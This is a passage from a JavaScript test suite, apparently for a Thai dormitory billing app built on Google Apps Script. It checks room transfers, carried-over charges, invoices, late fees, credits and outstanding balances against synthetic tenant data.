  check('พังตอนเขียนทะเบียนห้อง → ย้อนครบ (รวมเลขมิเตอร์ย้ายออก)', [bad2.ok, snap() === before], [false, true]);
  const ok2 = as('transfer.confirm', { tenancyId: TZ, toRoom: '216', moveDate: TODAY, meterElecAfter: 1010, lines: [], contract: { mode: 'new', templateId: 'ไม่มีจริง' } });
  check('ทำสัญญาใหม่โดยเลือกแม่แบบที่ไม่มี → ปฏิเสธ ไม่เปลี่ยนอะไร', [ok2.ok, snap() === before], [false, true]);
  clearSheet_(SHEETS.CONTRACT_TEMPLATES);
  as('contractTpl.save', { name: 'แม่แบบทดสอบ 2f', html: '<p>ข้อตกลงทดสอบ</p>' });
  const tpl = readRows_(SHEETS.CONTRACT_TEMPLATES)[0];
  check('มีแม่แบบสัญญาให้เลือก (เพื่อทดสอบทำสัญญาใหม่)', !!tpl, true);
  const okC = tpl ? as('transfer.confirm', { tenancyId: TZ, toRoom: '216', moveDate: TODAY, meterElecAfter: 1010, lines: [], contract: { mode: 'new', templateId: tpl.id, contractStart: TODAY, contractMonths: 6 } }) : { ok: true, data: { tenancy: { id: '' } } };
  const nz = tpl ? tnRow(okC.data.tenancy.id) : {};
  check('ทำสัญญาใหม่จากแม่แบบ: สัญญาเริ่มวันย้าย 6 เดือน · ข้อความเฉพาะห้องไม่ถูกคัดลอก', tpl ? [okC.ok, nz.contractStart, nz.contractMonths, nz.contractEnd === tenContractEnd_(TODAY, 6), nz.templateId === tpl.id, nz.contractHtml] : [true, TODAY, 6, true, true, ''], [true, TODAY, 6, true, true, '']);

  // ---- ไฟล์สำรอง ----
  const dump = billBackupDump_();
  check('ไฟล์สำรองมี RoomTransfers และ BillCarryLines · ไม่มีชื่อผู้เช่าในตารางย้ายห้อง',
    [!!dump.sheets.RoomTransfers && dump.sheets.RoomTransfers.length > 0, !!dump.sheets.BillCarryLines && dump.sheets.BillCarryLines.length > 0, JSON.stringify(dump.sheets.RoomTransfers).indexOf(nameA) < 0], [true, true, true]);
  wipe();
}
console.log('\n── 2f-2. ย้ายห้อง (ขั้น 3): บิลเดือนที่ย้าย · รายการยกยอดเข้าบิล · ห้องเดิมเป็นฝ่ายเดียวกัน (ยอดค้าง/เครดิต/ค่าปรับ) ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const TODAY = todayIso_(), M2 = TODAY.slice(0, 7), M1 = billMonthAdd_(M2, -1), M0 = billMonthAdd_(M1, -1), M3 = billMonthAdd_(M2, 1);
  const lastD = billInvDate_(M1, 31).iso;
  const wipe = () => [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.FINANCE, SHEETS.BILL_METERS, SHEETS.BILL_ROOMS, SHEETS.ROOM_CONDITIONS,
    SHEETS.BOOKINGS, SHEETS.ROOM_TRANSFERS, SHEETS.BILL_CARRY_LINES, SHEETS.HORGA_RECEIPTS].forEach(clearSheet_);
  wipe();
  ['INV', 'RC', 'RD', 'RI'].forEach(pf => [M0, M1, M2, M3].forEach(m => PropertiesService.getScriptProperties().deleteProperty('BILL_' + pf + '_HW_' + m.replace('-', ''))));
  horgaSeqReset_();
  transferChainReset_();
  const freeRoom = r => { const x = readRows_(SHEETS.ROOMS).filter(q => q.room === r)[0]; updateRow_(SHEETS.ROOMS, x._row, Object.assign({}, x, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })); };
  ['511', '512', '514', '515', '411', '412', '414', '415'].forEach(freeRoom);
  const mk = (room, name, mi) => { const r = as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '0812345678' }, moveInDate: mi, contractStart: mi, contractMonths: 12 } }); if (!r.ok) throw new Error(room + ' ' + r.error); return r.data.tenancy.id; };
  const billRoom = (room, rent, late) => insertRow_(SHEETS.BILL_ROOMS, { room: room, rentRoom: rent, rentFurniture: 0, elecMethod: 'ไม่เก็บ', elecRate: '', elecParams: '{}', waterMethod: 'ไม่เก็บ', waterRate: '', lateFeeMode: late === false ? '' : 'ปิด' });
  const tnRow = id => findRow_(SHEETS.TENANCIES, id);
  const g = m => as('billInv.get', { month: m }).data;
  const rowOf = (d, k) => d.rooms.filter(r => r.key === k)[0] || {};
  const issue = (m, key, total) => as('billInv.issue', { month: m, rooms: [key], expect: { [key]: total } });
  const carryRows = tid => readRows_(SHEETS.BILL_CARRY_LINES).filter(c => c.tenancyId === tid);
  const carryLines = r => (r.lines || []).filter(l => l.carryId);
  const move = (tid, to, date, lines) => as('transfer.confirm', { tenancyId: tid, toRoom: to, moveDate: date, noElec: true, lines: lines || [] });
  ['511', '514', '414'].forEach(r => billRoom(r, 3000));
  ['512', '515', '415'].forEach(r => billRoom(r, 4000));
  billRoom('411', 3000, false); billRoom('412', 4000, false);      // ห้อง 411/412 ใช้โหมดค่าปรับของตึก (ทดสอบค่าปรับข้ามห้อง) · ที่เหลือปิดค่าปรับเพื่อให้ยอดตรงเป๊ะ

  // ---- (ก) เดือนที่ย้าย: ผู้เช่าใหม่ไม่มี INV · ผู้เช่าเดิมแถว ended ออกได้เต็มเดือน ----
  const T1 = mk('511', 'ผู้เช่า จีหนึ่ง', M0 + '-01');
  const c1 = move(T1, '512', M1 + '-01');
  check('ย้ายห้อง 511 → 512 วันที่ 1 ของเดือนก่อน (เดือน ' + M1 + ') สำเร็จ', [c1.ok, c1.error], [true, undefined]);
  const N1 = c1.ok ? c1.data.tenancy.id : '';
  const d1 = g(M1), r512 = rowOf(d1, '512'), r511e = rowOf(d1, '511|' + T1);
  check('ก-1 (ย้ายวันที่ 1): ผู้เช่าใหม่ห้อง 512 ไม่มี INV เดือนที่ย้าย — ไม่สมบูรณ์ + coveredByTransfer + ข้อความ "ย้ายห้องเดือนนี้ — ค่าห้องคิดที่ห้องเดิม"',
    [r512.status === BILL_INV_INCOMPLETE, r512.coveredByTransfer, (r512.reasons || []).join('|'), (r512.lines || []).length], [true, true, 'ย้ายห้องเดือนนี้ — ค่าห้องคิดที่ห้องเดิม', 0]);
  check('ก-1: แถวผู้เช่าเดิม (ended) ของห้อง 511 เดือนที่ย้าย = พร้อมออก ค่าเช่าเต็มเดือน 3,000',
    [r511e.status === BILL_INV_READY, r511e.ended, r511e.total], [true, true, 300000]);
  const rf1 = as('billInv.issue', { month: M1, rooms: ['512'], expect: { '512': 0 } });
  check('ก-1: ออก INV ของ 512 เดือนที่ย้าย → ปฏิเสธ (ย้ายห้อง) ไม่ออกเลข', [rf1.ok && rf1.data.results[0].ok, /ย้ายห้อง/.test(String(rf1.ok ? rf1.data.results[0].error : rf1.error)), readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '512').length], [false, true, 0]);
  const i1 = issue(M1, '511|' + T1, 300000);
  check('ก-1: ออก INV แถวผู้เช่าเดิมของเดือนที่ย้ายได้ (ค่าเช่าเต็ม)', [i1.ok, i1.ok && i1.data.results[0].ok, i1.ok && i1.data.results[0].total], [true, true, 300000]);
  const r512m2 = rowOf(g(M2), '512');
  check('ก-1: เดือนถัดไป (' + M2 + ') ผู้เช่าใหม่ 512 พร้อมออก ค่าเช่า 4,000', [r512m2.status === BILL_INV_READY, r512m2.total, r512m2.coveredByTransfer || false], [true, 400000, false]);

  const T2 = mk('514', 'ผู้เช่า จีสอง', M0 + '-01');
  const c2 = move(T2, '515', lastD, [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }]);
  check('ย้ายห้อง 514 → 515 วันสุดท้ายของเดือนก่อน (' + lastD + ') สำเร็จ', [c2.ok, c2.error], [true, undefined]);
  const N2 = c2.ok ? c2.data.tenancy.id : '';
  const d1b = g(M1);
  check('ก-2 (ย้ายวันสุดท้าย): ผู้เช่าใหม่ 515 ไม่มี INV เดือนที่ย้าย · แถวผู้เช่าเดิม 514 ออกได้เต็มเดือน · สรุปนับ coveredTransfer',
    [rowOf(d1b, '515').coveredByTransfer, rowOf(d1b, '515').status === BILL_INV_INCOMPLETE, rowOf(d1b, '514|' + T2).status === BILL_INV_READY, rowOf(d1b, '514|' + T2).total, d1b.summary.coveredTransfer], [true, true, true, 300000, 2]);

  // ---- (ข) รายการยกยอดเข้าบิลถัดไป ----
  const cl = carryRows(N2)[0] || {};
  const m2a = rowOf(g(M2), '515');
  check('ข-1: ร่างบิลเดือนถัดไปของ 515: ค่าเช่า 4,000 + ยกยอดทำความสะอาด 500 (บรรทัดมี carryId) = 4,500 · ยกยอดมาก่อนรายการที่เจ้าของเพิ่ม',
    [m2a.status === BILL_INV_READY, carryLines(m2a).map(l => l.carryId === cl.id && l.satang), m2a.total], [true, [50000], 450000]);
  const sv = as('billInv.saveDraft', { month: M2, room: '515', extras: [{ kind: 'extra', label: 'ค่าซ่อม', amount: 10 }] });
  const m2b = sv.ok ? rowOf(sv.data, '515') : {};
  check('ข-2: บันทึกร่าง (เพิ่มรายการเอง) ไม่ทำให้รายการยกยอดหาย · ยกยอดอยู่ก่อนรายการเพิ่มเอง · ยอด 4,510',
    [sv.ok, carryLines(m2b).length, (m2b.lines || []).map(l => l.carryId ? 'carry' : l.key).join(','), m2b.total], [true, 1, 'rent,carry,extra-0', 451000]);
  const iss2 = issue(M2, '515', 451000);
  check('ข-3: ออกบิลแล้ว → รายการยกยอดถูกใช้ (ใช้แล้ว) · บิลเก็บบรรทัดที่ตรึงไว้พร้อม carryId', [iss2.ok && iss2.data.results[0].ok, transferCarryUsedMap_('')[cl.id] && transferCarryUsedMap_('')[cl.id].status, transferCarryView_(findRow_(SHEETS.BILL_CARRY_LINES, cl.id), transferCarryUsedMap_('')).used],
    [true, 'ออกแล้ว', true]);
  const inv515 = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '515' && r.month === M2 && r.status === 'ออกแล้ว')[0] || {};
  const cx = as('billInv.cancel', { id: inv515.id, reason: 'ทดสอบยกเลิกบิล' });
  const m2c = rowOf(g(M2), '515');
  check('ข-4: ยกเลิก INV → รายการยกยอดกลับเป็นรอ (ร่างใหม่ดึงเข้าบิลอีกครั้ง 1 บรรทัด) · ไม่มีบิลที่ไม่ยกเลิกอ้างอยู่',
    [cx.ok, Object.keys(transferCarryUsedMap_('')).length, carryLines(m2c).length, m2c.status === BILL_INV_READY], [true, 0, 1, true]);
  const iss2b = issue(M2, '515', rowOf(g(M2), '515').total);
  const refs = readRows_(SHEETS.BILL_INVOICES).filter(r => r.status !== 'ยกเลิก' && String(r.lines).indexOf(cl.id) >= 0).length;
  check('ข-5: ออกใหม่ได้ · รายการยกยอดเดียวกันอยู่ในบิลที่ไม่ยกเลิกเพียงใบเดียว', [iss2b.ok && iss2b.data.results[0].ok, refs], [true, 1]);
  const addC = as('transfer.carry.save', { tenancyId: N2, label: 'ค่าอื่น ๆ', amountSatang: 20000 });
  const r515m2 = rowOf(g(M2), '515'), r515m3 = rowOf(g(M3), '515');
  check('ข-6: เดือนแรกออกบิลไปแล้ว → รายการยกยอดที่เพิ่มทีหลังไปอยู่ร่างบิลเดือนถัดไป (ไม่เข้าเดือนที่ออกแล้ว · ไม่เข้าทั้งสองเดือน)',
    [addC.ok, carryLines(r515m2).map(l => l.satang), carryLines(r515m3).map(l => l.satang), r515m3.total], [true, [50000], [20000], 420000]);

  // ---- (ค) ฝ่ายเดียวกัน: บิลห้องเดิมจ่ายจากห้องใหม่ ----
  const T3 = mk('411', 'ผู้เช่า จีสาม', M0 + '-01');
  const i30 = issue(M0, '411', 300000);
  const c3 = move(T3, '412', M1 + '-15');
  const N3 = c3.ok ? c3.data.tenancy.id : '';
  const i31 = issue(M1, '411|' + T3, rowOf(g(M1), '411|' + T3).total);      // รวมค่าปรับจากบิลเดือนก่อนของผู้เช่าคนเดียวกัน
  check('เตรียมข้อมูล: บิลเก่าห้อง 411 เดือน ' + M0 + ' + ' + M1 + ' (แถวผู้เช่าเดิม) ออกแล้ว ยังไม่จ่าย', [i30.ok && i30.data.results[0].ok, c3.ok, i31.ok ? i31.data.results[0].ok || i31.data.results[0].error : i31.error], [true, true, true]);
  const invs3 = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '411' && r.status === 'ออกแล้ว').sort((a, b) => String(a.month).localeCompare(String(b.month)));
  const dn = invs3.map(r => r.docNo), sum3 = invs3.reduce((t, r) => t + Math.round(Number(r.total)), 0), tot1 = Math.round(Number(invs3[1] ? invs3[1].total : 0));
  const r412 = rowOf(g(M2), '412');
  check('ค-1 ค่าปรับ: INV แรกของห้องใหม่ใช้บิลเดือนก่อน (บิลสุดท้ายของห้องเดิม) เป็นต้นทาง · มีบรรทัดค่าปรับไม่เกิน 1 · ยอดค้างเดิมแสดงทั้งสองใบ',
    [r412.late && r412.late.srcDocNo, (r412.lines || []).filter(l => l.key === 'late').length <= 1, r412.prevDue.map(x => x.docNo)], [dn[1], true, dn]);
  const out = as('billPay.outstanding', {}).data.rooms, o412 = out.filter(r => r.room === '412')[0], o411 = out.filter(r => r.room === '411')[0];
  check('ค-2 ยอดค้าง: ห้องใหม่ 412 แสดงบิลค้างของห้องเดิม 2 ใบ รวม 6,000 · ห้องเดิม 411 ไม่แสดงซ้ำ (กันนับสองรอบ)',
    [o412.invoices.map(i => i.docNo), o412.outstanding === sum3, o411.invoices.length, o411.outstanding], [dn, true, 0, 0]);
  const partyN3 = { name: findRow_(SHEETS.TENANTS, tnRow(N3).tenantId).name, tenancyId: N3 };
  const invA = readRows_(SHEETS.BILL_INVOICES), payA = readRows_(SHEETS.BILL_PAYMENTS);
  check('ค-3 ตัวเลือกผู้จ่าย: ผู้เช่าเดิมในห้องใหม่ = ฝ่ายเดียวกัน ไม่แยกเป็นตัวเลือก · เลือกผู้เช่าเดิมโดยรหัส → ได้ฝ่ายปัจจุบัน',
    [billPayerChoices_('412', partyN3, invA, payA).length, billPayResolvePayer_('412', partyN3, '', T3, invA, payA).payerTenancyId === N3], [1, true]);
  const mt = as('billPay.match', { amount: tot1, payDate: TODAY }).data.matches.filter(x => x.docNo === dn[1])[0];
  check('ค-4 จับคู่สลิป: บิลห้องเดิมที่ค้างเสนอให้จับคู่ได้ ในนามห้องปัจจุบัน 412', [!!mt, mt && mt.room, mt && mt.invId === invs3[1].id], [true, '412', true]);
  const tb = tenancyBills_(tnRow(N3), tenantMap_());
  check('ค-5 แท็บผู้เช่า: บิลของการเข้าพักใหม่รวมบิลห้องเดิม · ยอดค้างครบทั้งสองใบ', [tb.invoices.map(i => i.docNo), tb.outstanding === sum3], [dn, true]);
  // ผู้เช่าคนใหม่ในห้องเดิม (ไม่ใช่สายย้ายห้อง) ต้องไม่เห็นบิลของผู้เช่าเดิม
  const T3x = mk('411', 'ผู้เช่า จีสามใหม่', M1 + '-20');
  const partyX = { name: findRow_(SHEETS.TENANTS, tnRow(T3x).tenantId).name, tenancyId: T3x };
  check('ค-6 ไม่ใช่สายย้ายห้อง: คนใหม่ในห้อง 411 ไม่มียอดค้าง/เครดิตของผู้เช่าเดิม · ผู้เช่าเดิมกับผู้เช่าห้องใหม่เป็นคนละฝ่ายกับคนใหม่',
    [billPayOpenInvoices_('411', invA, payA, partyX).length, billSameParty_(partyX, partyN3), billSameParty_({ name: 'x', tenancyId: T3 }, partyN3)], [0, false, true]);
  const rec = as('billPay.record', { room: '412', payDate: TODAY, amount: sum3 + 50000, channel: 'เงินสด', confirm: true });
  const pay = readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.room === '412')[0] || {};
  check('ค-7 จ่ายจากห้องใหม่: ตัดบิลห้องเดิมครบ 2 ใบ (เก่าสุดก่อน) · เหลือเครดิต 500', [rec.ok, JSON.parse(pay.allocations || '[]').map(a => a.docNo), Number(pay.creditAdded)], [true, dn, 50000]);
  const o412b = as('billPay.outstanding', {}).data.rooms.filter(r => r.room === '412')[0];
  const m2n3 = rowOf(g(M2), '412');
  check('ค-8: หลังจ่าย ห้อง 412 ไม่มียอดค้าง · เครดิต 500 · ร่างบิลเดือนถัดไปหักเครดิต 500', [o412b.invoices.length, o412b.credit, m2n3.creditApplied], [0, 50000, 50000]);

  // ---- (ง) เครดิตที่จ่ายเกินไว้ที่ห้องเดิม ตามไปห้องใหม่ ----
  const T4 = mk('414', 'ผู้เช่า จีสี่', M0 + '-01');
  const p4 = as('billPay.record', { room: '414', payDate: TODAY, amount: 70000, channel: 'เงินสด', confirm: true });
  const c4 = move(T4, '415', M1 + '-10');
  const o4 = as('billPay.outstanding', {}).data.rooms, o415 = o4.filter(r => r.room === '415')[0], o414 = o4.filter(r => r.room === '414')[0];
  const r415 = rowOf(g(M2), '415');
  check('ง: เครดิต 700 ที่ผู้เช่าเดิมจ่ายเกินที่ห้อง 414 → ห้อง 415 เห็นเครดิต 700 · ห้อง 414 ไม่แสดงซ้ำ · ร่างบิลหักเครดิต 700',
    [p4.ok, c4.ok, o415.credit, o414.credit, r415.creditApplied, (r415.lines || []).filter(l => l.key === 'credit').map(l => l.satang)], [true, true, 70000, 0, 70000, [-70000]]);


  // ================= 2f-3: เคสเพิ่มจากผู้ตรวจ (เครดิตสองห้อง · สายที่ปลายทางจบแล้ว · ยกยอด→RO · A→B→C · A→B→A · ยอดติดลบ · ไม่มีบิลเดือนแรก · 2e ห้องว่าง) ----
  ['111', '112', '114', '115', '211', '212', '214', '215', '216', '311', '312', '314', '315', '316', '416'].forEach(freeRoom);
  [['111', 3000], ['114', 3000], ['211', 3000], ['214', 3000], ['311', 3000], ['314', 3000], ['315', 3000], ['416', 3000], ['112', 4000], ['115', 4000], ['212', 4000], ['215', 4000], ['216', 4000], ['312', 4000], ['316', 4000]].forEach(x => billRoom(x[0], x[1]));
  const stateOf = r => readRows_(SHEETS.BILL_CARRY_LINES).filter(c => c.tenancyId === r);
  const outRoom = r => as('billPay.outstanding', {}).data.rooms.filter(x => x.room === r)[0];

  // เครดิตที่จ่ายเกินไว้ที่ห้องเดิม ใช้ได้ครั้งเดียวทั้งสาย (ใช้ที่ห้องใหม่แล้ว ห้องเดิมต้องหักออก)
  const TA3 = mk('111', 'ผู้เช่า จีห้า', M0 + '-01');
  as('billPay.record', { room: '111', payDate: TODAY, amount: 70000, channel: 'เงินสด', confirm: true });
  const cA3 = move(TA3, '112', M1 + '-10'), NA3 = cA3.ok ? cA3.data.tenancy.id : '';
  const dA = g(M2), nA = rowOf(dA, '112'), oA = rowOf(g(M1), '111|' + TA3);
  check('เครดิตสองห้อง: ก่อนใช้ ทั้งแถวผู้เช่าเดิมและร่างห้องใหม่เห็นเครดิต 700', [cA3.ok, nA.creditApplied, oA.creditApplied], [true, 70000, 70000]);
  const iA = issue(M2, '112', nA.total);
  const invA3 = readRows_(SHEETS.BILL_INVOICES), payA3 = readRows_(SHEETS.BILL_PAYMENTS);
  const pOld = { name: 'x', tenancyId: TA3 }, pNew = { name: 'x', tenancyId: NA3 };
  check('เครดิตสองห้อง: ออกบิลห้องใหม่ใช้เครดิตแล้ว → แถวผู้เช่าเดิมของห้อง 111 เครดิตเหลือ 0 (กันใช้ซ้ำ) · เครดิตคำนวณตรงกันทั้งสองทิศ',
    [iA.ok && iA.data.results[0].ok, rowOf(g(M1), '111|' + TA3).creditApplied || 0, billPayCredit_('111', invA3, payA3, '', pOld), billPayCredit_('112', invA3, payA3, '', pNew)], [true, 0, 0, 0]);

  // สายที่การเข้าพักสุดท้ายจบแล้ว: ยอดค้างของห้องแรกยังจ่ายได้ที่ห้องสุดท้าย (ห้องแรกไม่แสดงซ้ำ)
  const TB3 = mk('114', 'ผู้เช่า จีหก', M0 + '-01');
  const cB3 = move(TB3, '115', M1 + '-10'), NB3 = cB3.ok ? cB3.data.tenancy.id : '';
  const iB3 = issue(M1, '114|' + TB3, rowOf(g(M1), '114|' + TB3).total);
  as('tenancy.end', { id: NB3, moveOutDate: M2 + '-01', reason: 'ทดสอบ' });
  tenancyAutoEnd_();
  const oB114 = outRoom('114'), oB115 = outRoom('115');
  check('สายที่ปลายทางจบแล้ว: บิลห้อง 114 แสดงที่ห้อง 115 ห้องเดียว', [iB3.ok && iB3.data.results[0].ok, tnRow(NB3).status, oB115.invoices.length, oB114.invoices.length], [true, 'ended', 1, 0]);

  // การเข้าพักใหม่จบในเดือนที่ย้าย: รายการยกยอดเข้าใบย้ายออก (RO) · ยกเลิก RO แล้วกลับเป็นรอ
  const TC3 = mk('211', 'ผู้เช่า จีเจ็ด', M0 + '-01');
  const cC3 = move(TC3, '212', M1 + '-05', [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }]), NC3 = cC3.ok ? cC3.data.tenancy.id : '';
  const dro = as('moveout.draft.save', { tenancyId: NC3, mode: 'normal', moveOutDate: M1 + '-20', lines: [] });
  const roLines = dro.ok ? dro.data.receipt.lines : [];
  const cfo = dro.ok ? as('moveout.confirm', { id: dro.data.receipt.id, payDate: TODAY, channel: 'เงินสด' }) : { ok: false };
  const carC = stateOf(NC3)[0] || {};
  check('ยกยอด→ใบย้ายออก: ร่าง RO มีบรรทัดรายการยกยอด 500 · ยืนยันแล้วรายการเป็น "ใช้ในใบย้ายออก" ผูกใบ · ยอดใบ 500',
    [dro.ok, roLines.map(l => l.key.indexOf('carry_') === 0 && l.satang), cfo.ok, carC.status, carC.note === (dro.ok ? dro.data.receipt.id : ''), cfo.ok && cfo.data.receipt.amountSatang], [true, [50000], true, 'ใช้ในใบย้ายออก', true, 50000]);
  const cxo = cfo.ok ? as('moveout.cancel', { id: dro.data.receipt.id, reason: 'ทดสอบยกเลิกใบ' }) : { ok: false };
  check('ยกเลิกใบ RO → รายการยกยอดกลับเป็นรอ', [cxo.ok, (stateOf(NC3)[0] || {}).status], [true, 'รอ']);

  // A → B → C ในเดือนเดียว: รายการยกยอดค้างส่งต่อ · ย้อนการย้ายครั้งสองแล้วคืนกลับ
  const TE = mk('214', 'ผู้เช่า จีแปด', M0 + '-01');
  const cE1 = move(TE, '215', M1 + '-05', [{ key: 'clean_0', label: 'ทำความสะอาด', satang: 20000 }]), NE2 = cE1.ok ? cE1.data.tenancy.id : '';
  const cE2 = move(NE2, '216', M1 + '-20', [{ key: 'clean_0', label: 'ทำความสะอาด', satang: 30000 }]), NE3 = cE2.ok ? cE2.data.tenancy.id : '';
  const dE1 = g(M1), dE2 = g(M2);
  check('A→B→C เดือนเดียว: ห้อง 215 และ 216 ไม่มี INV เดือนที่ย้าย · ห้อง 214 ออกได้เต็มเดือน · ห้อง 215 แถวผู้เช่าเดิมก็ไม่มี INV',
    [cE1.ok, cE2.ok, rowOf(dE1, '216').coveredByTransfer, rowOf(dE1, '215|' + NE2).coveredByTransfer, rowOf(dE1, '214|' + TE).status === BILL_INV_READY], [true, true, true, true, true]);
  check('A→B→C: รายการยกยอดของห้องแรก (200) ส่งต่อมาห้องที่สาม + ของการย้ายครั้งที่สอง (300) · ร่างบิลห้อง 216 = 4,000 + 500',
    [stateOf(NE3).map(c => c.amountSatang + c.status).sort(), rowOf(dE2, '216').total], [['20000รอ', '30000รอ'], 450000]);
  as('transfer.cancel', { id: cE2.data.transfer.id, reason: 'ย้ายผิดห้อง' });
  check('ย้อนการย้ายครั้งสอง: รายการ 200 กลับไปการเข้าพักห้อง 215 (ยังรอ) · ของครั้งสองถูกยกเลิก', [stateOf(NE2).map(c => c.amountSatang + c.status), stateOf(NE3).map(c => c.status)], [['20000รอ'], ['ยกเลิก']]);

  // A → B → A: ห้องเดิมกลับมาเป็นห้องปลายทาง — สายเดียวกัน ไม่แยกตัวเลือกผู้จ่าย ไม่นับยอดซ้ำ
  const TF = mk('311', 'ผู้เช่า จีเก้า', M0 + '-01');
  const cF1 = move(TF, '312', M1 + '-05'), NF2 = cF1.ok ? cF1.data.tenancy.id : '';
  const iF = issue(M1, '311|' + TF, rowOf(g(M1), '311|' + TF).total);
  const cF2 = move(NF2, '311', M1 + '-20'), NF3 = cF2.ok ? cF2.data.tenancy.id : '';
  const invF = readRows_(SHEETS.BILL_INVOICES), payF = readRows_(SHEETS.BILL_PAYMENTS), pF3 = { name: 'x', tenancyId: NF3 };
  check('A→B→A: ย้ายกลับห้อง 311 ได้ · ฝ่ายผู้เช่าเดิมและรอบใหม่เป็นฝ่ายเดียวกัน · ตัวเลือกผู้จ่ายห้อง 311 มี 1 · ยอดค้างบิลเดิมของ 311 แสดงที่ 311 ใบเดียว · ห้อง 312 ไม่แสดงซ้ำ',
    [iF.ok && iF.data.results[0].ok, cF1.ok && cF2.ok, billSameParty_({ name: 'x', tenancyId: TF }, pF3), billPayerChoices_('311', pF3, invF, payF).length, outRoom('311').invoices.length, outRoom('312').invoices.length], [true, true, true, 1, 1, 0]);

  // รายการยกยอดติดลบทำให้ยอดบิลติดลบ: บอกชื่อรายการ + ไปแก้ที่หน้าย้ายห้อง · ไม่ออกบิลเดือนแรก (ไม่ต้องออกเรียงเดือน) รายการไปเดือนถัดไป
  const TG = mk('315', 'ผู้เช่า จีสิบ', M0 + '-01');
  const cG = move(TG, '316', M1 + '-10', [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }]), NG = cG.ok ? cG.data.tenancy.id : '';
  const m3 = rowOf(g(M3), '316'), m2g = rowOf(g(M2), '316');
  check('ไม่ออกบิลเดือนแรก (' + M2 + '): ร่างเดือนถัดไป (' + M3 + ') ก็ดึงรายการยกยอดเข้าบิล · ออกเดือน ' + M3 + ' แล้วร่างเดือน ' + M2 + ' ไม่มีรายการนี้อีก',
    (() => { const a = [carryLines(m2g).length, carryLines(m3).length]; const i = issue(M3, '316', m3.total); a.push(i.ok && i.data.results[0].ok, carryLines(rowOf(g(M2), '316')).length); return a; })(), [1, 1, true, 0]);
  const neg = as('transfer.carry.save', { tenancyId: NG, label: 'ส่วนลดพิเศษ', amountSatang: -999999 });
  const nm = rowOf(g(M2), '316');
  check('ยอดติดลบจากรายการยกยอด: ไม่สมบูรณ์ · เหตุผลระบุชื่อรายการและให้แก้ที่หน้าย้ายห้อง', [neg.ok, nm.status === BILL_INV_INCOMPLETE, /ส่วนลดพิเศษ/.test((nm.reasons || []).join('|')), /ย้ายห้อง/.test((nm.reasons || []).join('|'))], [true, true, true, true]);
  as('transfer.carry.save', { id: neg.ok ? neg.data.carry.id : '', delete: true });
  check('ลบรายการติดลบ → บิลกลับมาพร้อมออก', rowOf(g(M2), '316').status === BILL_INV_READY, true);

  // ผู้เช่าชื่อซ้ำที่ไม่เกี่ยวกัน (คนละการเข้าพัก ไม่ใช่สายย้ายห้อง) ไม่เห็นบิลของกันและกัน
  const TP = mk('314', 'ผู้เช่า ชื่อซ้ำ', M0 + '-01');
  as('tenancy.end', { id: TP, moveOutDate: M1 + '-10', reason: 'ทดสอบ' }); tenancyAutoEnd_();
  const TQ = mk('314', 'ผู้เช่า ชื่อซ้ำ', M1 + '-20');
  const iP = issue(M1, '314|' + TP, rowOf(g(M1), '314|' + TP).total);
  const invP = readRows_(SHEETS.BILL_INVOICES), payP = readRows_(SHEETS.BILL_PAYMENTS);
  check('ชื่อซ้ำไม่ใช่สายเดียวกัน: บิลค้างของผู้เช่าเก่าไม่ติดผู้เช่าใหม่ · ไม่ใช่ฝ่ายเดียวกัน',
    [iP.ok && iP.data.results[0].ok, billPayOpenInvoices_('314', invP, payP, { name: 'ผู้เช่า ชื่อซ้ำ', tenancyId: TQ }).length, billSameParty_({ name: 'ผู้เช่า ชื่อซ้ำ', tenancyId: TP }, { name: 'ผู้เช่า ชื่อซ้ำ', tenancyId: TQ })], [true, 0, false]);

  // 2e ย้ายออกในห้องว่าง: ทำงานเหมือนเดิม (ไม่มีแถวผู้เช่าเดิมแยก — เฉพาะที่จบด้วยการย้ายห้องเท่านั้นที่เปลี่ยน)
  const TR = mk('416', 'ผู้เช่า จีสิบเอ็ด', M0 + '-01');
  as('tenancy.end', { id: TR, moveOutDate: M1 + '-10', reason: 'ทดสอบ' }); tenancyAutoEnd_();
  const dR = g(M1);
  check('2e ห้องว่างหลังย้ายออก (ไม่ใช่ย้ายห้อง): พฤติกรรมเดิม — แถวห้องเดียวเป็นห้องว่าง ไม่มีแถว ended แยก', [!!rowOf(dR, '416|' + TR).room, rowOf(dR, '416').occupied], [false, false]);

  const dump = billBackupDump_();
  check('ไฟล์สำรองมีรายการยกยอดที่ใช้ในบิล (carryId ในบรรทัดบิลไปกับตาราง BillInvoices)', JSON.stringify(dump.sheets.BillInvoices).indexOf(cl.id) >= 0, true);
  wipe();
  transferChainReset_();
}
console.log('\n── 2f-4. ย้ายห้อง: รายงานเงินประกัน (ถือครั้งเดียว) · ย้อนการย้าย (ใบ/ลิงก์เซ็น/จอง/มิเตอร์ตั้งต้น/ร่าง) · เงินประกัน · ค่าไฟบังคับกรอก ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const TODAY = todayIso_(), addD = n => tenAddDays_(TODAY, n), M2 = TODAY.slice(0, 7);
  const wipe = () => [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.FINANCE, SHEETS.BILL_METERS, SHEETS.BILL_ROOMS, SHEETS.ROOM_CONDITIONS,
    SHEETS.BOOKINGS, SHEETS.ROOM_TRANSFERS, SHEETS.BILL_CARRY_LINES, SHEETS.HORGA_RECEIPTS, SHEETS.SIGN_LINKS].forEach(clearSheet_);
  wipe();
  ['RD', 'RC', 'RI'].forEach(pf => PropertiesService.getScriptProperties().deleteProperty('BILL_' + pf + '_HW_' + M2.replace('-', '')));
  const freeRoom = r => { const x = readRows_(SHEETS.ROOMS).filter(q => q.room === r)[0]; updateRow_(SHEETS.ROOMS, x._row, Object.assign({}, x, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })); };
